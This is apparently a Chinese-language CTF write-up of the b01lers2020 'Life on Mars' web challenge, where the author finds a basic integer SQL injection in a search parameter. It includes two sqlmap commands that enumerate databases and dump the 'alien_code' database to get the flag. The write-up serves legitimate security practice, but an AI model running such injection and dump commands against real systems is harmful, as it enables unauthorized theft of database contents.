---
title: "[b01lers2020]Life on Mars"
category: "笔记"
date: "2024-07-15T14:09:00+08:00"
slug: "b01lers2020-life-on-mars"
excerpt: "sql注入，信息搜集"
tags: ["CTF","Web"]
series: "CTF 刷题记录"
seriesOrder: 12
image: "/assets/template/cover-terminal.webp"
cardPosition: "50% 50%"
---

## sql注入，信息搜集

![](/assets/legacy/6e9e439984a3.webp)

打开之后大脑一片空白，不知道入手点在哪，信息什么都查不到，最后抓包抓到了东西

![](/assets/legacy/3d4637343702.webp)

发现抓包的时候出现了两个参数，直接在网页上访问一下

![](/assets/legacy/6525f61c0f9c.webp)

发现爆装备了，在这里我卡了挺久的，最后是看其他师傅的wp发现这里是sql注入，就是一个最基础的整形注入，

![](/assets/legacy/88e0a0d944b8.webp)

![](/assets/legacy/e67e7287d124.webp)

![](/assets/legacy/440fda23e80c.webp)

确定了之后我们直接上sqlmap

```
python sqlmap.py -u http://02cf228b-5b04-4c11-8620-7c88de0db19e.node5.buuoj.cn:81/query?search=amazonis_planitia --dbs
爆出库名
```

![](/assets/legacy/4fe6e5e84479.webp)

```
python sqlmap.py -u http://02cf228b-5b04-4c11-8620-7c88de0db19e.node5.buuoj.cn:81/query?search=amazonis_planitia -D alien_code --all
爆出数据
```

得到flag

![](/assets/legacy/00c7ca6b7840.webp)
